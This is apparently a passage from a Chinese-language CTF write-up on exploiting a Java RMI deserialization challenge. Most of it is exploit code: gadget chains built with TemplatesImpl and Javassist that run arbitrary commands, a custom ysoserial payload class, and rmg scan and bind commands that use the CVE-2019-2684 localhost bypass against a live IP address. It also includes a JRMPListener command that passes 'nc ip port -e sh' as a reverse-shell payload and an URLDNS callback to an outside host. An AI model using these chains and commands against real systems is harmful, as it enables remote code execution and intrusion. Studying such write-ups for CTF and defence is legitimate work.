        UnicastRef unicastRef =  (UnicastRef)field.get(ref);
        LiveRef liveRef = (LiveRef) getFieldValue(unicastRef,"ref");
        TCPEndpoint tcpEndpoint = (TCPEndpoint)getFieldValue(liveRef,"ep");
        setValue(tcpEndpoint,"host","8.129.42.140");

        //RemoteObjectInvocationHandler
        Class<?>  c = Class.forName("java.rmi.server.RemoteObjectInvocationHandler");
        Constructor<?> constructor = c.getDeclaredConstructors()[0];
        constructor.setAccessible(true);
        RemoteObjectInvocationHandler RemoteObjectInvocationHandler = (java.rmi.server.RemoteObjectInvocationHandler) constructor.newInstance(ref);

//由于失去了AnnouceInvocationHandler，这些都不用了
//        // 当触发FactoryInter.getObject()方法时，返回值就被修改为tmpl
//
//        // test :  factory.toString();
//
//        //MyInvocationHandler 的 invoke 方法触发 FactoryInter 的 getObject
//        //并且会调用 method.invoke(返回值,args)
//        //此时返回值被我们使用动态代理改为了 TemplatesImpl
//        //接下来需要 method 是 newTransformer()，就可以触发调用链了
//        Class<?>       clazz          = Class.forName("com.ctf.threermi.MyInvocationHandler");
//        Constructor<?> ofdConstructor = clazz.getDeclaredConstructors()[0];
//        ofdConstructor.setAccessible(true);
//        // 使用动态代理出的 ObjectFactory 类实例化 ObjectFactoryDelegatingInvocationHandler
//        //InvocationHandler ofdHandler = (InvocationHandler) ofdConstructor.newInstance(factory);
//        InvocationHandler ofdHandler = (InvocationHandler) ofdConstructor.newInstance();
//        setValue(ofdHandler,"object",factory);
//
//        //HashMap hashMap = (HashMap) Proxy.newProxyInstance(ClassLoader.getSystemClassLoader(),HashMap.class.getInterfaces(),ofdHandler);
//        //hashMap.get(1);
//        // MyInvocationHandler 本身就是个 InvocationHandler
//        // 使用它来代理一个类，这样在这个类调用时将会触发 MyInvocationHandler 的 invoke 方法
//        // 我们用它代理一个既是 Type 类型又是 Templates(TemplatesImpl 父类) 类型的类
//        // 这样这个代理类同时拥有两个类的方法，既能被强转为 TypeProvider.getType() 的返回值，又可以在其中找到 newTransformer 方法
//        Friend typeTemplateProxy = (Friend) Proxy.newProxyInstance(ClassLoader.getSystemClassLoader(),
//                new Class[]{Friend.class, Templates.class}, ofdHandler);
//
//        // 接下来代理  UserInter 的 getGirlFriend() 方法，使其返回我们创建的 (UserInter)typeTemplateProxy 代理类
//        HashMap<String, Object> map2 = new HashMap<>();
//        map2.put("getGirlFriend", typeTemplateProxy);
//
//        InvocationHandler newInvocationHandler = (InvocationHandler) constructor.newInstance(Target.class, map2);
//
//        Class<?> typeProviderClass = Class.forName("com.ctf.threermi.UserInter");
//        // 使用 AnnotationInvocationHandler 动态代理 TypeProvider 的 getType 方法，使其返回 typeTemplateProxy

        // 下面缺参数User，直接代理一个User
        final UserInter userr = (UserInter) Proxy.newProxyInstance(UserInter.class.getClassLoader(),new Class[]{UserInter.class, Remote.class},RemoteObjectInvocationHandler);

//        Object typeProviderProxy = Proxy.newProxyInstance(ClassLoader.getSystemClassLoader(),
//                new Class[]{UserInter}, newInvocationHandler);

        // 初始化 Gadget
        Class<?>       clazz2 = Class.forName("com.ctf.threermi.Gadget");
        Constructor<?> cons   = clazz2.getDeclaredConstructors()[0];
        cons.setAccessible(true);
        // 由于 MethodInvokeTypeProvider 初始化时会立即调用  ReflectionUtils.invokeMethod(method, provider.getType())
        // 所以初始化时我们随便给个 Method，methodName 我们使用反射写进去
        //Object objects = cons.newInstance(typeProviderProxy, Object.class.getMethod("toString"), 0);
        Object objects = cons.newInstance();

        setValue(objects,"mName","newTransformer");
        setValue(objects,"user",userr);

        serialize(objects);
        unserialize("ser1.bin");

    }
}
```

这个还是有问题，我们修改一下UserImpl

结果

```
package exp;

import com.ctf.threermi.FactoryInter;
import com.ctf.threermi.Friend;
import com.ctf.threermi.MyInvocationHandler;
import com.ctf.threermi.UserInter;
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import javassist.ClassPool;
import javassist.CtClass;
import javassist.CtConstructor;
import sun.rmi.server.UnicastRef;
import sun.rmi.transport.LiveRef;
import sun.rmi.transport.tcp.TCPEndpoint;

import javax.xml.transform.Templates;
import java.io.*;
import java.lang.annotation.Target;
import java.lang.reflect.*;
import java.rmi.Remote;
import java.rmi.RemoteException;
import java.rmi.registry.LocateRegistry;
import java.rmi.registry.Registry;
import java.rmi.server.RemoteObjectInvocationHandler;
import java.rmi.server.UnicastRemoteObject;
import java.util.HashMap;

import static exp.RealDemo.getTemplatesImpl;
import static exp.RealDemo.setValue;
import static sun.reflect.misc.FieldUtil.getField;

class UserImpl implements UserInter {
    Registry registry;
    {
        try {
            registry = LocateRegistry.getRegistry(5004);
        } catch (RemoteException e) {
            e.printStackTrace();
        }
    }

    @Override
    public String sayHello(String paramString) throws RemoteException {
        return null;
    }

    @Override
    public Friend getGirlFriend() throws RemoteException {
        FactoryInter factoryInter = null;//annotationInvocationHandler
        try {
            final Class<?>[] allIfaces = (Class<?>[]) Array.newInstance(Class.class, 2);
            allIfaces[0] = FactoryInter.class;
            allIfaces[1] = Remote.class;
            factoryInter = (FactoryInter) Proxy.newProxyInstance(FactoryInter.class.getClassLoader(),allIfaces,Proxy.getInvocationHandler(registry.lookup("factory")));
        } catch (Exception e) {
            e.printStackTrace();
        }

        final MyInvocationHandler myInvocationHandler = new MyInvocationHandler();
        try {
            setValue(myInvocationHandler,"object",factoryInter);
        } catch (Exception e) {
            e.printStackTrace();
        }
        final Friend friend = (Friend)Proxy.newProxyInstance(myInvocationHandler,Friend.class, Templates.class);
        return friend;

    }
}
class FactoryImpl implements FactoryInter{
    String cmd;
    @Override
    public Object getObject() {
        try {
            TemplatesImpl templates = new TemplatesImpl();
            setValue(templates, "_name", "aaa");
            getTemplatesImpl(this.cmd);
            setValue(templates, "_name", "aaa");

            byte[] code = getTemplatesImpl("calc");
            byte[][] bytecodes = {code};
            setValue(templates, "_bytecodes", bytecodes);
            setValue(templates, "_tfactory", new TransformerFactoryImpl());
            return templates;
        } catch (Exception e) {
            throw new RuntimeException(e);
        }
    }
}

public class RealDemo {
    public  static  void  serialize(Object obj) throws IOException {
        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("ser1.bin"));
        oos.writeObject(obj);
    }

    public  static  Object  unserialize(String Filename) throws IOException, ClassNotFoundException {
        ObjectInputStream ois = new ObjectInputStream(new FileInputStream(Filename));
        Object obj = ois.readObject();
        return obj;
    }

    public static void setValue(Object target, String name, Object value) throws Exception {
        Class c = target.getClass();
        Field field = c.getDeclaredField(name);
        field.setAccessible(true);
        field.set(target,value);
    }

    public static byte[] getTemplatesImpl(String cmd) {
        try {
            ClassPool pool = ClassPool.getDefault();
            CtClass ctClass = pool.makeClass("Evil");
            CtClass superClass = pool.get("com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet");
            ctClass.setSuperclass(superClass);
            CtConstructor constructor = ctClass.makeClassInitializer();
            constructor.setBody(" try {\n" +
                    " Runtime.getRuntime().exec(\"" + cmd +
                    "\");\n" +
                    " } catch (Exception ignored) {\n" +
                    " }");
            byte[] bytes = ctClass.toBytecode();
            ctClass.defrost();
            return bytes;
        } catch (Exception e) {
            e.printStackTrace();
            return new byte[]{};
        }
    }

    public static Object getFieldValue(final Object obj, final String fieldName) throws Exception {
        final Field field = getField(obj.getClass(), fieldName);
        return field.get(obj);
    }

    public static void main(String[] args) throws Exception {

        //RmiServer的代码
        Registry registry = LocateRegistry.createRegistry(7777);
        FactoryImpl factoryImpl = new FactoryImpl();
        // bind可以绑多个
        registry.bind("factoryImpl", UnicastRemoteObject.exportObject(factoryImpl, 7777));

        userImpl user = new userImpl();
        registry.bind("UserImpl", UnicastRemoteObject.exportObject(user, 7777));

        //制造ref
        //        ((UnicastRef) ((RemoteObjectInvocationHandler) ref).ref).getLiveRef().getEndpoint().getClass()
        InvocationHandler ref = Proxy.getInvocationHandler(registry.lookup("UserImpl"));
        Field field =  ref.getClass().getSuperclass().getDeclaredField("ref");
        field.setAccessible(true);
        UnicastRef unicastRef =  (UnicastRef)field.get(ref);
        LiveRef liveRef = (LiveRef) getFieldValue(unicastRef,"ref");
        TCPEndpoint tcpEndpoint = (TCPEndpoint)getFieldValue(liveRef,"ep");
        setValue(tcpEndpoint,"host","8.129.42.140");

        //RemoteObjectInvocationHandler
        Class<?>  c = Class.forName("java.rmi.server.RemoteObjectInvocationHandler");
        Constructor<?> constructor = c.getDeclaredConstructors()[0];
        constructor.setAccessible(true);
        RemoteObjectInvocationHandler RemoteObjectInvocationHandler = (java.rmi.server.RemoteObjectInvocationHandler) constructor.newInstance(ref);

//由于失去了AnnouceInvocationHandler，这些都不用了
//        // 当触发FactoryInter.getObject()方法时，返回值就被修改为tmpl
//
//        // test :  factory.toString();
//
//        //MyInvocationHandler 的 invoke 方法触发 FactoryInter 的 getObject
//        //并且会调用 method.invoke(返回值,args)
//        //此时返回值被我们使用动态代理改为了 TemplatesImpl
//        //接下来需要 method 是 newTransformer()，就可以触发调用链了
//        Class<?>       clazz          = Class.forName("com.ctf.threermi.MyInvocationHandler");
//        Constructor<?> ofdConstructor = clazz.getDeclaredConstructors()[0];
//        ofdConstructor.setAccessible(true);
//        // 使用动态代理出的 ObjectFactory 类实例化 ObjectFactoryDelegatingInvocationHandler
//        //InvocationHandler ofdHandler = (InvocationHandler) ofdConstructor.newInstance(factory);
//        InvocationHandler ofdHandler = (InvocationHandler) ofdConstructor.newInstance();
//        setValue(ofdHandler,"object",factory);
//
//        //HashMap hashMap = (HashMap) Proxy.newProxyInstance(ClassLoader.getSystemClassLoader(),HashMap.class.getInterfaces(),ofdHandler);
//        //hashMap.get(1);
//        // MyInvocationHandler 本身就是个 InvocationHandler
//        // 使用它来代理一个类，这样在这个类调用时将会触发 MyInvocationHandler 的 invoke 方法
//        // 我们用它代理一个既是 Type 类型又是 Templates(TemplatesImpl 父类) 类型的类
//        // 这样这个代理类同时拥有两个类的方法，既能被强转为 TypeProvider.getType() 的返回值，又可以在其中找到 newTransformer 方法
//        Friend typeTemplateProxy = (Friend) Proxy.newProxyInstance(ClassLoader.getSystemClassLoader(),
//                new Class[]{Friend.class, Templates.class}, ofdHandler);
//
//        // 接下来代理  UserInter 的 getGirlFriend() 方法，使其返回我们创建的 (UserInter)typeTemplateProxy 代理类
//        HashMap<String, Object> map2 = new HashMap<>();
//        map2.put("getGirlFriend", typeTemplateProxy);
//
//        InvocationHandler newInvocationHandler = (InvocationHandler) constructor.newInstance(Target.class, map2);
//
//        Class<?> typeProviderClass = Class.forName("com.ctf.threermi.UserInter");
//        // 使用 AnnotationInvocationHandler 动态代理 TypeProvider 的 getType 方法，使其返回 typeTemplateProxy

        // 下面缺参数User，直接代理一个User
        final UserInter userr = (UserInter) Proxy.newProxyInstance(UserInter.class.getClassLoader(),new Class[]{UserInter.class, Remote.class},RemoteObjectInvocationHandler);

//        Object typeProviderProxy = Proxy.newProxyInstance(ClassLoader.getSystemClassLoader(),
//                new Class[]{UserInter}, newInvocationHandler);

        // 初始化 Gadget
        Class<?>       clazz2 = Class.forName("com.ctf.threermi.Gadget");
        Constructor<?> cons   = clazz2.getDeclaredConstructors()[0];
        cons.setAccessible(true);
        // 由于 MethodInvokeTypeProvider 初始化时会立即调用  ReflectionUtils.invokeMethod(method, provider.getType())
        // 所以初始化时我们随便给个 Method，methodName 我们使用反射写进去
        //Object objects = cons.newInstance(typeProviderProxy, Object.class.getMethod("toString"), 0);
        Object objects = cons.newInstance();

        setValue(objects,"mName","newTransformer");
        setValue(objects,"user",userr);

        serialize(objects);
        unserialize("ser1.bin");

    }
}
```

里面还有问题，算了，应该学学魔改Yso，不应该手搓的

仔细一想还是效率的原因，手搓bug太多了

## exp

### URLDNS

<https://github.com/qtc-de/remote-method-guesser>

效果挺好，记录一下当时

```
PS D:\study\rmg> java -jar .\rmg-5.0.0-jar-with-dependencies.jar scan 8.129.42.140 --ports 1098-8081
[+] Scanning 6984 Ports on 8.129.42.140 for RMI services.
[+]
[-]     Caught unexpected java.rmi.ConnectIOException during portscan operation.
[-]     Please report this to improve rmg :)
[-]     StackTrace:
java.rmi.ConnectIOException: Exception creating connection to: 8.129.42.140; nested exception is:
        java.net.SocketTimeoutException: Connect timed out
        at java.rmi/sun.rmi.transport.tcp.TCPEndpoint.newSocket(TCPEndpoint.java:637)
        at java.rmi/sun.rmi.transport.tcp.TCPChannel.createConnection(TCPChannel.java:217)
        at java.rmi/sun.rmi.transport.tcp.TCPChannel.newConnection(TCPChannel.java:204)
        at java.rmi/sun.rmi.server.UnicastRef.newCall(UnicastRef.java:345)
        at eu.tneitzel.rmg.networking.RMIEndpoint.unmanagedCall(RMIEndpoint.java:263)
        at eu.tneitzel.rmg.operations.PortScanner$PortScanWorker.scanAct(PortScanner.java:248)
        at eu.tneitzel.rmg.operations.PortScanner$PortScanWorker.run(PortScanner.java:182)
        at java.base/java.util.concurrent.ForkJoinTask$RunnableExecuteAction.exec(ForkJoinTask.java:1423)
        at java.base/java.util.concurrent.ForkJoinTask.doExec(ForkJoinTask.java:387)
        at java.base/java.util.concurrent.ForkJoinPool$WorkQueue.topLevelExec(ForkJoinPool.java:1312)
        at java.base/java.util.concurrent.ForkJoinPool.scan(ForkJoinPool.java:1843)
        at java.base/java.util.concurrent.ForkJoinPool.runWorker(ForkJoinPool.java:1808)
        at java.base/java.util.concurrent.ForkJoinWorkerThread.run(ForkJoinWorkerThread.java:188)
Caused by: java.net.SocketTimeoutException: Connect timed out
        at java.base/sun.nio.ch.NioSocketImpl.timedFinishConnect(NioSocketImpl.java:546)
        at java.base/sun.nio.ch.NioSocketImpl.connect(NioSocketImpl.java:592)
        at java.base/java.net.SocksSocketImpl.connect(SocksSocketImpl.java:327)
        at java.base/java.net.Socket.connect(Socket.java:751)
        at eu.tneitzel.rmg.networking.TimeoutSocketFactory.createSocket(TimeoutSocketFactory.java:57)
        at java.rmi/sun.rmi.transport.tcp.TCPEndpoint.newSocket(TCPEndpoint.java:619)
        ... 12 more
[+]     [HIT] Found RMI service(s) on 8.129.42.140:1099  (Registry, DGC)
[+]     [13967 / 13967] [#############################] 100%
[+]
[+] Portscan finished.
PS D:\study\rmg> java -jar .\rmg-5.0.0-jar-with-dependencies.jar enum 8.129.42.140 1099
[+] RMI registry bound names:
[+]
[+]     - ctf
[+]             --> com.ctf.threermi.UserInter (unknown class)
[+]                 Endpoint: 172.19.0.2:46483  CSF: RMISocketFactory  ObjID: [-28f27ab1:18df04e8ec1:-7fff, 1001789442495291446]
[+]
[+] RMI server codebase enumeration:
[+]
[+]     - The remote server does not expose any codebases.
[+]
[+] RMI server String unmarshalling enumeration:
[+]
[+]     - Caught ClassNotFoundException during lookup call.
[+]       --> The type java.lang.String is unmarshalled via readObject().
[+]       Configuration Status: Outdated
[+]
[+] RMI server useCodebaseOnly enumeration:
[+]
[+]     - Caught ClassCastException during lookup call.
[+]       --> The server ignored the provided codebase (useCodebaseOnly=true).
[+]       Configuration Status: Current Default
[+]
[+] RMI registry localhost bypass enumeration (CVE-2019-2684):
[+]
[+]     - Caught NotBoundException during unbind call (unbind was accepted).
[+]       Vulnerability Status: Vulnerable
[+]
[+] RMI Security Manager enumeration:
[+]
[+]     - Caught Exception containing 'no security manager' during RMI call.
[+]       --> The server does not use a Security Manager.
[+]       Configuration Status: Current Default
[+]
[+] RMI server JEP290 enumeration:
[+]
[+]     - DGC rejected deserialization of java.util.HashMap (JEP290 is installed).
[+]       Vulnerability Status: Non Vulnerable
[+]
[+] RMI registry JEP290 bypass enumeration:
[+]
[+]     - Caught IllegalArgumentException after sending An Trinh gadget.
[+]       Vulnerability Status: Vulnerable
[+]
[+] RMI ActivationSystem enumeration:
[+]
[+]     - Caught NoSuchObjectException during activate call (activator not present).
[+]       Configuration Status: Current Default
```

主要是注意到CVE-2019-2684，待会可以

```
PS D:\study\rmg> java -jar .\rmg-5.0.0-jar-with-dependencies.jar bind 8.129.42.140 1099 8.129.42.140:1234 my-object --localhost-bypass
[+] Binding name my-object to javax.management.remote.rmi.RMIServerImpl_Stub
[+]
[+]     Encountered no Exception during bind call.
[+]     Bind operation was probably successful.
```

测试一下yso联动（urldns）

```
 D:\study\jdk\jdk8u65\bin\java.exe -cp .\ysoserial.jar ysoserial.exploit.JRMPListener 1234 URLDNS "http://2b7faf67a3.ipv6.1433.eu.org"
```

![image-20240304141024000](./images/22.webp)

![image-20240304141752039](./images/23.webp)

urldns可以，但是比较蛋疼的是绑了一次就要使用rebind

构造好exp -》 jar包（yso）

要用这种方法

![image-20240304142937828](./images/24.webp)

主清单是GeneratePayload

build成后有个签名报错

![image-20240304143057639](./images/25.webp)

解决方法是压缩包工具打开jar并删除签名文件

![image-20240304143159799](./images/26.webp)

llt大哥听了表示无语

![image-20240304143240103](./images/27.webp)

### RCE

rceExp

```
package ysoserial.payloads;

import com.ctf.threermi.*;
import sun.rmi.server.UnicastRef;
import sun.rmi.transport.LiveRef;
import sun.rmi.transport.tcp.TCPEndpoint;
import ysoserial.payloads.util.Gadgets;
import ysoserial.payloads.util.PayloadRunner;
import ysoserial.payloads.util.Reflections;

import javax.xml.transform.Templates;
import java.lang.reflect.Array;
import java.lang.reflect.Field;
import java.lang.reflect.InvocationHandler;
import java.lang.reflect.Proxy;
import java.rmi.Remote;
import java.rmi.RemoteException;
import java.rmi.registry.LocateRegistry;
import java.rmi.registry.Registry;
import java.rmi.server.RemoteObjectInvocationHandler;
import java.rmi.server.RemoteRef;
import java.rmi.server.UnicastRemoteObject;

/*
/*
    Gadget chain:
        Gadget.readObject()
            UserInter(Proxy).getGirlFriend()
                RemoteObjectInvocationHandler.invoke()
                    UnicastRef.invoke()
                        StreamRemoteCall#executeCall()
                            UserInter.getGirlFriend()
                        Templates(Proxy).newTransformer()
                     MyInvocationHandler.invoke()
                        FactoryInter(Proxy).getObject()
                            RemoteObjectInvocationHandler.invoke()
                                UnicastRef.invoke()
                                    StreamRemoteCall#executeCall()
                                        FactoryInter.getObject()
             Method.invoke()
                            TemplatesImpl.newTransformer()
                                TemplatesImpl.getTransletInstance()
                                    TemplatesImpl.defineTransletClasses()
                                        TemplatesImpl.TransletClassLoader.defineClass()
                                            Pwner*(Javassist-generated).<static init>
                                                Runtime.exec()
 */
 */
class UserImpl implements UserInter {
    Registry registry;
    {
        try {
            registry = LocateRegistry.getRegistry(7777);
        } catch (RemoteException e) {
            e.printStackTrace();
        }
    }

    @Override
    public String sayHello(String paramString) throws RemoteException {
        return null;
    }

    @Override
    public Friend getGirlFriend() throws RemoteException {
        FactoryInter factoryInter = null;//annotationInvocationHandler
        try {
            final Class<?>[] allIfaces = (Class<?>[]) Array.newInstance(Class.class, 2);
            allIfaces[0] = FactoryInter.class;
            allIfaces[1] = Remote.class;
            factoryInter = (FactoryInter) Proxy.newProxyInstance(FactoryInter.class.getClassLoader(),allIfaces,Proxy.getInvocationHandler(registry.lookup("factory")));
        } catch (Exception e) {
            e.printStackTrace();
        }

        final MyInvocationHandler myInvocationHandler = new MyInvocationHandler();
        try {
            Reflections.setFieldValue(myInvocationHandler,"object",factoryInter);
        } catch (Exception e) {
            e.printStackTrace();
        }
        final Friend friend = Gadgets.createProxy(myInvocationHandler,Friend.class, Templates.class);
        return friend;

    }
}
class FactoryImpl implements FactoryInter{
    String cmd;
    @Override
    public Object getObject() throws Exception {
        return Gadgets.createTemplatesImpl(this.cmd);
    }
}

public class TCTF3rmiExp extends PayloadRunner implements ObjectPayload<Object> {

    public Object getObject(final String command) throws Exception {
        int evilServerPort = 7777;
        Registry registry = LocateRegistry.createRegistry(evilServerPort);
        UserImpl user1 = new UserImpl();
        registry.bind("UserImpl", UnicastRemoteObject.exportObject(user1, evilServerPort));
        FactoryImpl factoryImpl = new FactoryImpl();
        Reflections.setFieldValue(factoryImpl,"cmd",command);
        registry.bind("factory", UnicastRemoteObject.exportObject(factoryImpl, evilServerPort));
//        ((UnicastRef) ((RemoteObjectInvocationHandler) ref).ref).getLiveRef().getEndpoint().getClass()
        InvocationHandler ref = Proxy.getInvocationHandler(registry.lookup("UserImpl"));

        Field field =  ref.getClass().getSuperclass().getDeclaredField("ref");
        field.setAccessible(true);
        UnicastRef unicastRef =  (UnicastRef)field.get(ref);
        LiveRef liveRef = (LiveRef) Reflections.getFieldValue(unicastRef,"ref");
        TCPEndpoint tcpEndpoint = (TCPEndpoint)Reflections.getFieldValue(liveRef,"ep");
        Reflections.setFieldValue(tcpEndpoint,"host","10.122.207.125");

        RemoteObjectInvocationHandler remoteObjectInvocationHandler = new RemoteObjectInvocationHandler((RemoteRef) Reflections.getFieldValue(ref,"ref"));
        final UserInter user = (UserInter) Proxy.newProxyInstance(UserInter.class.getClassLoader(),new Class[]{UserInter.class,Remote.class},remoteObjectInvocationHandler);
        Gadget gadget = new Gadget();
        Reflections.setFieldValue(gadget,"user",user);
        Reflections.setFieldValue(gadget,"mName","newTransformer");

        return gadget;
    }
    public static void main(String[] args) throws Exception {
        PayloadRunner.run(TCTF3rmiExp.class, args);
    }

}
```

本地可以复现，注意LocateRegistry.getRegistry(7777);和evilPort要一致

![image-20240308005125053](./images/28.webp)

```
D:\study\jdk\jdk8u65\bin\java.exe -cp .\ysoserial.jar ysoserial.exploit.JRMPListener 4444 TCTF3rmiExp 'nc ip port -e sh'
```

远程复现不了，不知道为什么，也试过jdk版本了，本地windows起了一个一模一样的环境，也没有办法复现

![image-20240308010719786](./images/29.webp)

这些回显都有，所以我怀疑还是附件有毛病
